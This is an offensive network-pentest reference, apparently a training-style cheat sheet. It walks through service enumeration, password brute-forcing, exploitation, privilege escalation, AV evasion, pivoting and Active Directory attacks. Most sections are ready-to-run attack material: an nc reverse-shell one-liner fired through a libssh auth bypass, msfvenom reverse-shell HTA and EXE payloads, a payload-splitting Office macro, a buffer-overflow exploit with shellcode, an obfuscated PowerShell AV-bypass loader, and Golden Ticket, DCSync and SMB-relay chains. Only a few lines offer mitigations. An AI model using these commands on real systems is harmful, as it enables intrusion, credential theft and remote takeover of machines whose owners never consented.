# Network Security & Internal Pentest Reference

Operator-focused reference for network-layer reconnaissance, service enumeration, exploitation, privilege escalation, and Active Directory attack chains. Covers the full internal-pentest path: from protocol/port fundamentals and per-service enumeration, through vuln scanning, client-side and password attacks, into post-exploitation pivoting, buffer overflow, AV evasion, and AD domain compromise. Read this when working an internal/network engagement, enumerating an open port, escalating privileges on a Windows/Linux host, or pivoting through a compromised foothold.

## Contents
- Networking Fundamentals (ports, OSI, troubleshooting, cabling)
- Open Ports — Per-Service Enumeration & Attacks
- Vulnerability Scanning (Nmap + Nessus)
- Client-Side Attacks
- Password Attacks
- Port Redirection & Tunneling (SSH)
- Privilege Escalation (Windows / Linux)
- Buffer Overflow (BOF)
- AV Evasion
- Post-Exploitation & Pivoting
- Active Directory

---

## Networking Fundamentals

### Core Protocol/Port Map
| Protocol | Port | Protocol | Port |
| --- | --- | --- | --- |
| HTTP | 80 | POP3 | 110 |
| HTTPS | 443 | IMAP | 143 |
| FTP | 21 | RDP | 3389 |
| SSH | 22 | NTP | 123 |
| Telnet | 23 | SNMP | 161 |
| SMTP | 25 | LDAP | 389 |
| DNS | 53 | SMTPS | 465 |
| DHCP | 67/68 | SIP | 5060/5061 |
| FTPS | 990 | | |

### OSI Model (layer → protocols)
- 7 Application — HTTP, FTP, SSH, DNS (end-user)
- 6 Presentation — SSL, SSH, IMAP, MPEG, JPEG (syntax/translation)
- 5 Session — APIs, Sockets (establish/manage/terminate)
- 4 Transport — TCP, UDP (reliable end-to-end)
- 3 Network — IP, ICMP, IPSec, IGMP (packets/routing)
- 2 Data Link — Ethernet, PPP, Switch (frames, MAC)
- 1 Physical — Fiber, copper, APs (raw bits)

### OSI Troubleshooting Commands (Linux)
```bash
ip -br -c link            # L1 physical iface status
ip neighbor show          # L2 ARP table (IP↔MAC)
ip -br -c address show    # L3 NIC IP/CIDR
ping <host|8.8.8.8>       # L3 connectivity
traceroute <host>         # L3 router path
nslookup <name>           # L3 DNS check
ss -tunlp4                # L4 sockets/ports
```

### Topologies & Cabling
- Topologies: Bus, Star (node→switch), Ring, Mesh (independent link per node-pair).
- Copper: CAT5=100Mbps, CAT5e=1G, CAT6=10G/55m, CAT6a/7=10G/100m, CAT8=40G/30m.
- Fiber single-mode: OS1 100Gbps/10km (indoor), OS2 100Gbps/200km (outdoor/MAN).

---

## Open Ports — Per-Service Enumeration & Attacks

### FTP (21)
```bash
nmap --script ftp-* -p 21 10.11.1.111
```

### SSH (22)
- Try `username:username`. User-enum vulnerable on OpenSSH **< 7.7**.
```bash
nmap 10.11.1.1 -p22 -sV                       # version
nc 10.11.1.1 22                               # banner
nmap -p22 IP --script ssh2-enum-algos         # algorithms
nmap -p22 IP --script ssh-hostkey --script-args ssh_hostkey=full   # weak keys
nmap -p22 IP --script ssh-auth-methods --script-args="ssh.user=admin"
ssh -v user@IP id                             # run cmd at auth (before shell)
ssh -v IP -o PreferredAuthentications=password   # force password auth
# Bruteforce
patator ssh_login host=IP port=22 user=root 0=unix_passwords.txt password=FILE0 -x ignore:mesg='Authentication failed.'
hydra -l user -P rockyou.txt -e s ssh://IP
medusa -h IP -u user -P rockyou.txt -e s -M ssh
ncrack --user user -P rockyou.txt ssh://IP
# LibSSH < 0.7.6 / 0.8.4 auth bypass (CVE-2018-10933)
python 46307.py IP 22 id
python 46307.py IP 22 "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc IP 80 >/tmp/f"
# User enum <7.7: exploit-db 45233 / ssh_user_enum.py
```
Tools: ssh-audit, shhgit (SSH key leaks), ssb.

### Telnet (23)
```bash
telnet 10.11.1.110     # banner
patator telnet_login host=IP inputs='FILE0\nFILE1' 0=user.txt 1=pass.txt persistent=0 prompt_re='Username: | Password:'
```

### SMTP (25)
```bash
nc -nvv IP 25; HELO foo
telnet IP 25; VRFY root
nmap --script=smtp-commands,smtp-enum-users,smtp-vuln-cve2010-4344,smtp-vuln-cve2011-1720,smtp-vuln-cve2011-1764 -p 25 IP
smtp-user-enum -M VRFY -U names.txt -t IP
# Open relay
use auxiliary/scanner/smtp/smtp_relay
# Unauth send: MAIL FROM:<admin@admin.com> / RCPT TO:<x> / DATA / . → 250 OK
```

### Whois (43) — SQLi-able
```bash
whois -h IP -p 43 "domain.com"
whois -h IP -p 43 "a') or 1=1#"
```

### DNS (53) — Zone transfer
```bash
dig AXFR domain.com @10.10.10.10
dnsrecon -t axfr -d domain
fierce -dns domain.com
```

### TFTP (69/UDP)
```bash
nmap -p69 --script=tftp-enum.nse IP   # vuln in server 1.3,1.4,1.9,2.1
```

### Finger (79)
```bash
finger @IP; finger admin@IP            # user enum
finger "|/bin/id@example.com"          # command injection
finger "|/bin/ls -a /@example.com"
```

### Kerberos (88)
```bash
nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN.LOCAL'" IP
GetNPUsers.py DOMAIN/ -usersfile user.txt -dc-ip IP -format hashcat   # AS-REP roast
impacket-GetUserSPNs DOMAIN/user:pass -request -format hashcat -outputfile out   # Kerberoast
python3 getTGT.py DOMAIN/user -hashes :ntlm_hash   # OPTH/PTK
python3 getTGT.py DOMAIN/user -aesKey <key>
psexec.py DOMAIN/user@host -k -no-pass            # use TGT
kerbrute.py -dc-ip IP -users users.txt -passwords pass.txt -domain DOMAIN
```
Tools: Rubeus, cerbero, SSSDKCMExtractor.

### POP3 (110)
```bash
telnet IP 110; USER pelle; PASS admin; list; retr 9
```

### RPCbind (111)
```bash
rpcinfo -p IP
rpcclient -U "" IP   # srvinfo, enumdomusers, getdompwinfo, querydominfo, netshareenum, netshareenumall
```

### MSRPC (135)
```bash
nmap IP --script=msrpc-enum
use exploit/windows/dcerpc/ms03_026_dcom
use auxiliary/scanner/dcerpc/endpoint_mapper   # also hidden, management, tcp_dcerpc_auditor
impacket-rpcdump
# Enum network interfaces: IOXIDResolver
```

### SMB (139/445)
```bash
# Enum
enum4linux -a 10.11.1.111
enum4linux-ng.py IP -A -C
nmblookup -A IP
nmap --script=smb-enum* --script-args=unsafe=1 -T5 IP
smbmap -H IP -R                       # shares recursive
smbclient -L //IP -N                  # list shares anon
smbclient -L //IP/ --option='client min protocol=NT1'   # fix NT_STATUS_CONNECTION_DISCONNECTED
# Null sessions
smbmap -H IP; rpcclient -U "" -N IP; smbclient //IP/IPC$ -N
# Vulns
nmap --script smb-vuln* -p139,445 -T4 -Pn IP   # incl ms08-067, ms17-010, conficker
# Exploit
use exploit/multi/samba/usermap_script
# Bruteforce
medusa -h IP -u user -P 10k-most-common.txt -M smbnt
# Mount
mount -t cifs -o username=user,password=password //IP/share /mnt/share
# GPP creds: \Policies\{REG}\MACHINE\Preferences\Groups\Groups.xml → gpp-decrypt
# CrackMapExec PtH
crackmapexec smb 10.55.100.0/23 -u LA-ITAdmin -H <hash> --local --lsa
# SMB signing not enabled: python3 RunFinger.py -i 172.21.0.0/24
winexe -U username //IP "cmd.exe" --system
```

### SNMP (161/162 UDP)
```bash
nmap -sU -p 161,162 --script=snmp-netstat,snmp-processes IP
snmp-check IP -c public|private|community
snmpwalk -c public -v1 IP 1
onesixtyone -c dict.txt 172.21.0.X
# MSF loot: snmp_enum, cisco_config_tftp, cisco_upload_file, snmp_enumshares, snmp_enumusers, snmp_login
```

### LDAP (389/636)
```bash
ldapsearch -h IP -p 389 -x -b "dc=mywebsite,dc=com"
windapsearch.py --dc-ip IP --users --full
```

### HTTPS (443)
- Read SSL cert for vhosts, clock skew, candidate usernames.
```bash
./testssl.sh -e -E -f -p -S -P -c -H -U TARGET-HOST > out.html   # check mod_ssl/OpenSSL → Openfuck
```

### IKE/ISAKMP (500)
```bash
ike-scan 10.11.1.111
```

### Rlogin (513)
```bash
rlogin -l root 10.11.1.111
```

### MSSQL (1433)
```bash
nmap -p 1433 --script=ms-sql-info.nse IP
use auxiliary/scanner/mssql/mssql_login; use exploit/windows/mssql/mssql_payload
sqsh -S IP -U sa     # xp_cmdshell 'date'
EXEC sp_execute_external_script @language=N'Python', @script=N'import os;os.system("whoami")'
```

### Oracle (1521)
```bash
tnscmd10g version -h IP; tnscmd10g status -h IP
nmap -p 1521 --script=oracle-tns-version,oracle-sid-brute,oracle-brute
./odat-libc2.5-i686 all -s IP -p 1521        # sidguesser, passwordguesser -d XE
# upload+exec shell: utlfile --putFile ... ; externaltable --exec
```

### Cisco (2000)
```bash
CAT -h ip -p 2000 -w rockyou.txt              # cisco-audit-tool
python siet.py -g -i 192.168.0.1              # cisco-smart-install (SIET)
```

### NFS (2049)
```bash
nmap -p 111,2049 --script nfs-ls,nfs-showmount
showmount -e IP
mount -t nfs IP:/ /tmp/NFS -o nolock
```

### MySQL (3306)
```bash
nmap --script=mysql-databases,mysql-empty-password,mysql-enum,mysql-info,mysql-vuln-cve2012-2122 IP -p 3306
mysql --host=IP -u root -p     # UDF 4.x/5.0 root→system priv-esc
```

### RDP (3389)
```bash
nmap -p 3389 --script=rdp-vuln-ms12-020.nse
rdesktop -u username -p password 10.11.1.111
ncrack --user Administrator -P passwords.txt rdp://IP
python crowbar.py -b rdp -s IP/32 -u admin -C rockyou.txt -v
```

### PostgreSQL (5432)
```bash
psql -h IP -U postgres -W      # default creds: postgres:postgres / postgres:password / admin:admin
pg_dump --host=IP --username=postgres --password --dbname=template1 --table='users' -f out
```

### VNC (5900)
```bash
nmap --script=vnc-info,vnc-brute,vnc-title -p 5900 IP
```

### CouchDB (5984) — CVE-2017-12635 RCE
```bash
curl -X GET http://IP:5984/_all_dbs
# create admin user (priv-esc via duplicate roles key)
curl -X PUT 'http://localhost:5984/_users/org.couchdb.user:chenny' --data-binary '{"type":"user","name":"chenny","roles":["_admin"],"roles":[],"password":"password"}'
```

### WinRM (5985)
```bash
evil-winrm -i IP -u Administrator -p 'password1'
evil-winrm -i IP -u Administrator -H 'hash-pass'    # PtH
```

### Redis (6379)
```bash
python redis.py 10.10.10.160 redis    # Redis-Server-Exploit
```

### Other
- MsDeploy (8172): `IP:8172/msdeploy.axd`
- ELK: 5601/9200 · MongoDB: 27017-19/27080/28017 · Oracle XML DB: 2100 (default creds)
- Unknown ports: `amap -d IP 8000`, `nc -nv IP 110`, sfuzz.

---

## Vulnerability Scanning (Nmap + Nessus)

```bash
# Nessus: sudo /etc/init.d/nessus start → http://localhost:8834
sudo nmap <ip>                         # basic
sudo nmap --script vuln <ip>           # NSE vuln scripts
sudo nmap -sV <ip>                     # version detection
sudo nmap -O <ip>                      # OS detection
sudo nmap -A <ip>                      # aggressive (OS+ver+script+traceroute)
sudo nmap -oN out.txt <ip>             # normal output (-oX xml, -oG grepable)
sudo nmap -f -D RND:10 <ip>            # firewall evasion: fragment + 10 decoys
sudo nmap --top-ports 1000 <ip>
sudo nmap -p 80,443 <ip>
sudo nmap -sU <ip>                     # UDP scan
sudo nmap -T4 -F <ip>                  # fast timing
sudo nmap -sn <ip>                     # ping/host discovery
ls /usr/share/nmap/scripts/            # list NSE
sudo nmap --script ssl-heartbleed <ip> # Heartbleed
```

---

## Client-Side Attacks

### Browser fingerprinting & HTA
- Tool: **fingerprintjs2** (JS unique-browser ID).
- HTA payload (`file.hta`) runs cmd via ActiveX:
```html
<script>
var x='cmd.exe';
new ActiveXObject('WScript.shell').Run(x);
</script>
<script>self.close()</script>
```
```bash
sudo cp file.hta /var/www/html/file2.hta
sudo msfvenom -p windows/shell_reverse_tcp LHOST=192.168.114.134 LPORT=4444 -f hta-psh -o /var/www/html/evil.hta
```

### Microsoft Office macro (split payload to evade AV)
```python
str="" # msfvenom payload
n=50
for i in range(0,len(str),n):
    print 'str = Str +"' + str[i:i+n] + '"'
```
```vba
Sub AutoOpen()
    test1
End Sub
Sub Doc_Open()
    test1
End Sub
Sub test1()
    Dim Str As String
    ' splitted payload here
    CreateObject("Wscript.shell").Run Str
End Sub
```
- OLE: embed `evil.bat` as a link object in `document.docm`.

---

## Password Attacks

### Hydra (HTTP POST form)
```bash
hydra -l admin -P pass.txt 192.168.1.12 http-post-form "/mutillidae/index.php?page=login.php:username=admin&password=^PASS^&login-php-submit-button=Login:Password incorrect"
```
- Format: `path:body_with_^PASS^_^USER^:failure_string`.

### Hydra (SSH)
```bash
hydra -l levi -p levi.txt ssh:192.168.1.12 -v
```

### Hash cracking
```bash
hashid '$6$efxS7PCQU0SZi33L$H7sW...'       # identify type
hashcat -a 0 -m 1800 hash.txt rockyou.txt  # -m 1800 = sha512crypt $6$
```

### Pass-The-Hash (mimikatz)
```text
privilege::debug
token::elevate
sekurlsa::pth /user:Administrator /domain:ignite.local /ntlm:32ed87bdb5fdc5e9cba88547376818d4
```

---

## Port Redirection & Tunneling (SSH)

```bash
# Local forward: reach target:remote-port via mediator
ssh -L localhost:local-port:target:remote-port user@mediator

# Remote forward: expose victim's 127.0.0.1:80 on attacker:8080
ssh -R 8080:127.0.0.1:80 kali@192.168.1.15

# Dynamic SOCKS proxy on local:8080
ssh -D 8080 user@ip
```

---

## Privilege Escalation (PrivEsc)

### Manual Enumeration (Windows / Linux)

| Area | Windows | Linux |
|---|---|---|
| Users | `whoami` / `net user` | `whoami` / `id` |
| Host | `systeminfo` / `hostname` | `uname -a` / `hostname` / `cat /etc/issue` |
| Processes/Services | `tasklist /svc` | `ps aux` |
| Network | `ipconfig /all` / `route print` / `netstat -ano` | `ip a` / `ifconfig` / `ss -anp` |
| Firewall | `netsh advfirewall show currentprofile` / `netsh advfirewall firewall show rule name=all` | `iptables -L` |
| Scheduled tasks | `schtasks /query /fo LIST /v` | `ls -lah /etc/cron*` |
| Installed apps/patches | `wmic product get name,version,vendor` / `wmic qfe get Caption,Description,HotFixID,InstalledOn` | `dpkg -l` |
| Read/Write files | `accesschk.exe -uws "Everyone" "C:/Program Files"` | `find / -writable -type d 2>/dev/null` |
| Disks/mounts | `mountvol` | `mount` |
| Drivers/modules | `driverquery.exe` | `lsmod` / `modinfo <MODULE_NAME>` |

- Also hunt **binaries that auto-elevate privileges**.

### Automated Enumeration Tools
- **Windows:** windows-privesc-checker, Watson, Sherlock, PowerUp, Windows-Exploit-Suggester, JAWS, WinPEAS (.exe/.bat)
- **Linux:** linPEAS, LinEnum

### Windows PrivEsc
- **Insecure file permissions** via PowerUp:
```powershell
Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass
Import-Module .\PowerUp.ps1
Invoke-AllChecks
```
- Check perms on a file: `icacls.exe "<FILE_PATH>"`
- **Unquoted service paths:** drop a malicious `.exe` into one of the unquoted path segments.

### Linux PrivEsc Checklist
- [ ] **Kernel exploit** — match kernel version to a known exploit, run it.
- [ ] **Sudo rights:** `sudo -l` (then GTFOBins-style escapes, e.g. `sudo vim -c ':!/bin/bash'`)
- [ ] **SUID/SGID files:** `find / -type f -perm -0400 -ls 2>/dev/null` (also `find / -perm -4000 -ls 2>/dev/null`)
- [ ] **Capabilities:** `getcap -r / 2>/dev/null`
- [ ] **Cron jobs:** `cat /etc/crontab`
- [ ] **PATH hijack:** `echo $PATH`; find writable dirs `find / -writable 2>/dev/null`; then:
```bash
export PATH=/tmp:$PATH
cd /tmp
echo "/bin/bash" > thm   # name = binary the privileged prog calls
# trigger the privileged binary that calls it relatively
```
- [ ] **NFS no_root_squash:** `showmount -e <ip>`; `cat /etc/exports` — if `no_root_squash`, mount share, drop SUID root binary.

---

## Buffer Overflow (BOF)

Index covers: VulnServer, Sync Breez Enterprise 10.0.28, Crashed CTF, BOF for Linux. (GitBook trick: append `.md` to any page URL for markdown; `?ask=<question>` for dynamic query.)

Standard workflow: **fuzz → EIP offset → jump point → bad chars → return address → shellcode**.

### BOF for Linux (crossfire 1.9.0 walkthrough)

**1. Lab setup**
```bash
sudo apt-get update -y
sudo apt-get install -y edb-debugger
sudo dpkg --add-architecture i386
echo "foreign-architecture i386" | sudo tee /etc/dpkg/dpkg.cfg.d/multiarch
sudo apt-get update
sudo apt-get install libc6:i386 libncurses5:i386 libstdc++6:i386
sudo apt-get install multiarch-support libxaw7 libxaw7-dev -y
sudo apt install checksec
wget www.offensive-security.com/crossfire.tar.gz
tar -zxf crossfire.tar.gz
sudo cp -r crossfire /usr/games/
checksec --file=/usr/games/crossfire/bin/crossfire
```

**2. Disable NX** (edit `/etc/default/grub`, then `sudo update-grub`):
```
GRUB_CMDLINE_LINUX_DEFAULT="quiet noexec=off noexec32=off"
```

**3. Fuzz** — protocol prefix is `\x11(setup sound `, suffix `\x90\x00#`:
```python
import socket
host="192.168.1.5"; port=13327
overflow='A'*4379
buffer="\x11(setup sound "+overflow+"\x90\x00#"
s=socket.socket(); s.connect((host,port)); print(s.recv(1024)); s.send(buffer); s.close()
```

**4. Control EIP** — put `msf-pattern_create` output in `overflow`, send, then:
`msf-pattern_offset -l 4379 -q <EIP_value>` → offset.

**5. Locate shellcode space** — offset confirmed at 4368; jump stub redirects into NOP/shellcode region:
```python
shell=b"\xda\xdb\xd9\x74\x24\xf4\xb8\xd0\xa3\x8b\x63\x5d"  # placeholder
step1='\x83\xC0\x0C\xFF\xE0\x90\x90'   # add eax,0x0C; jmp eax; nops
overflow="A"*4368 + '\x96\x45\x13\x08' + step1   # \x96\x45\x13\x08 = return addr
buffer="\x11(setup sound "+overflow+"\x90\x00#"
```

**6. Bad-char check** — same skeleton, inject bad-char pattern, diff in debugger (edb).

**7. Final exploit** — NOP sled + shellcode before the saved return address:
```python
shell=b"\xda\xdb\xd9\x74\x24\xf4\xb8\xd0\xa3\x8b\x63\x5d"
step1='\x83\xC0\x0C\xFF\xE0\x90\x90'
overflow='\x90'*16 + shell + '\x90'*(4368-16-len(shell)) + '\x96\x45\x13\x08' + step1
buffer="\x11(setup sound "+overflow+"\x90\x00#"
# listener: sudo nc -nlvp 443
```

---

## AV Evasion

### Detection methods (know what you're beating)
- **Signature-based** — known-malware hashes/signatures.
- **Heuristic-based** — static code-pattern analysis.
- **Behavioral-based** — runtime activity analysis.

### On-disk evasion
- **Packers** (compress/encrypt PE), **Obfuscators** (obscure logic), **Crypters** (encrypt PE vs sig detection), **Software Protectors** (anti-analysis/anti-tamper).

### In-memory evasion
- **Remote Process Memory Injection** — inject into a remote process's memory.
- **Reflective DLL Injection** — load DLL from memory, never touches disk.
- **Process Hollowing** — start suspended process, swap its image for malicious code.
- **Inline Hooking** — patch function pointers to redirect execution.

### Practical / manual
- Generate base payload:
```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.11.0.4 LPORT=4444 -f exe > binary.exe
```
- Loosen PowerShell policy:
```powershell
powershell Get-ExecutionPolicy -Scope CurrentUser
powershell Set-ExecutionPolicy -ExecutionPolicy Unrestricted -Scope CurrentUser
```
- One-line handler:
```bash
msfconsole -x "use exploit/multi/handler; set PAYLOAD windows/meterpreter/reverse_tcp; set LPORT 4444; set LHOST 192.168.1.6"
```
- PowerShell AV-bypass loader (base64 + syswow64 re-launch on x64):
```powershell
$jHs = '<BASE64_ENCODED_PAYLOAD>'
$e = [System.Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($jHs))
$TmU = "-e "
if([IntPtr]::Size -eq 8){
    $YZfX = $env:SystemRoot + "\syswow64\WindowsPowerShell\v1.0\powershell"
    iex "& $YZfX $TmU $e"
} else { iex "& powershell $TmU $e" }
```
- **Tools:** Shelter, TheFatRat, Empire (PS/Python post-exploit), Veil.

---

## Post-Exploitation & Pivoting

### Manual pivoting (no Metasploit) with Chisel + proxychains
1. **Discover live hosts:** `bash host_discovery.sh 10.10.2`
2. **Discover ports:** `bash port_discovery.sh <IP_ADDRESS>`
3. **Reverse port-forward with Chisel:**
```bash
# attacker
./chisel server --reverse -p 1234
# victim
./chisel client <ATTACKER_IP>:1234 R:80:<TARGET_IP>:80
```
4. **SOCKS tunnel across networks:**
```bash
# victim
./chisel client <ATTACKER_IP>:1234 R:socks
```
Then add the tunnel to `/etc/proxychains.conf`.
- **Automation:** `bash pivoting.sh NETWORK` (Pivoting_Enum script).

---

## Active Directory

### Components
- **Domain Controller** — runs AD DS, hosts directory store, does auth/authz, replicates.
- **AD DS Data Store** — `Ntds.dit` (password hashes, sensitive data) in `%SystemRoot%\NTDS`.
- **Logical:** Schema, Domains (child + trusts), Trees (two-way transitive trust), Forests (shared schema/config, enterprise+schema admins), OUs, Trusts, Objects.

### Initial Attack Vectors
- [ ] Start with **mitm6** or **Responder**; run a scan to generate traffic.
- [ ] Default creds on web logins; in-scope sites; printers, Jenkins; "think outside the box."

### Enumeration & Attack Chain (Kerberos)
```bash
nmap -T5 10.10.10.100
smbclient -L \\\\10.10.10.100\\
smbclient \\\\10.10.10.100\\Replication        # look for Groups.xml
```
- **GPP cPassword:** copy `cPassword` from `Groups.xml`, then `gpp-decrypt <cpassword>`.
- **PsExec with creds:** `psexec.py active.htp /svc_tags:<pass>@10.10.10.100`
- **Kerberoasting:** `python3 GetUserSPNs.py limbawy.local/ahmed:Password -dc-ip 192.168.1.10 -request` → save `TGS.txt` → `sudo john TGS.txt`
- **ASREPRoast:** `python3 GetNPUsers.py limbawy.local/levi -dc-ip 192.168.1.10` → `TGT.txt` → `sudo john TGT.txt`
- **BloodHound:** `bloodhound-python -u Levi -p Password -ns 192.168.1.10 -d limbawy.local -c All`
- **DCSync:** `python3 secretsdump.py limbawy.local/Levi:Password@192.168.1.10 -use-vss`
- **Golden Ticket (mimikatz):**
```
kerberos:golden /domain:limbawy.local /sid:S-1-5-21-1314916712-2918817657-636196047 /user:Administrator:13dadc78472c366a7cd1cea42347af18 /krbtgt:b3a2e1bb5cb5e94a27f1884d86bca6c2 /ptt
```

### LLMNR / NBT-NS Poisoning
```bash
responder -I tun0 -rdw
hashcat -m 5600 hashes.txt rockyou.txt
```
- **Defense:** disable LLMNR & NBT-NS; enforce strong passwords.

### SMB Relay
```bash
nmap --script=smb2-security-mode.nse -p 445 192.168.57.0/24   # find hosts w/o SMB signing
# Edit responder.conf: turn OFF SMB and HTTP
responder -I eth0 -rdw -w
ntlmrelayx.py -tf targets.txt -smb2support
```
- **Shell via MSF psexec:** `use exploit/.../psexec`; set `rhost/smbdomain/smppass`; `payload windows/x64/meterpreter/reverse_tcp`; `lhost eth0`; `run`.
- **Other exec methods:**
```bash
psexec.py marvel.local/fcastle:password1:@192.168.57.141
smbexec.py marvel.local/fcastle:password1:@192.168.57.141
wmiexec.py marvel.local/fcastle:password1:@192.168.57.141
```
- **Mitigation:** enable SMB signing, disable NTLM, account tiering, restrict local admin.

### IPv6 / mitm6 Attack
```bash
pip3 install mitm6
mitm6 -d marvel.local
ntlmrelayx.py -t ldaps://192.168.57.140 -wh fakewpad.marvel.local -l lootme
```
- Setup: add **AD CS** role for LDAP/cert abuse; targets DNS takeover + delegation impersonation.
- **Mitigation:** disable IPv6, disable WPAD, enable LDAP signing, put admins in Protected Users group.

### Other
- **Passback attack** — abuse printer/MFP credential passback (LDAP/SMTP relay to attacker host).
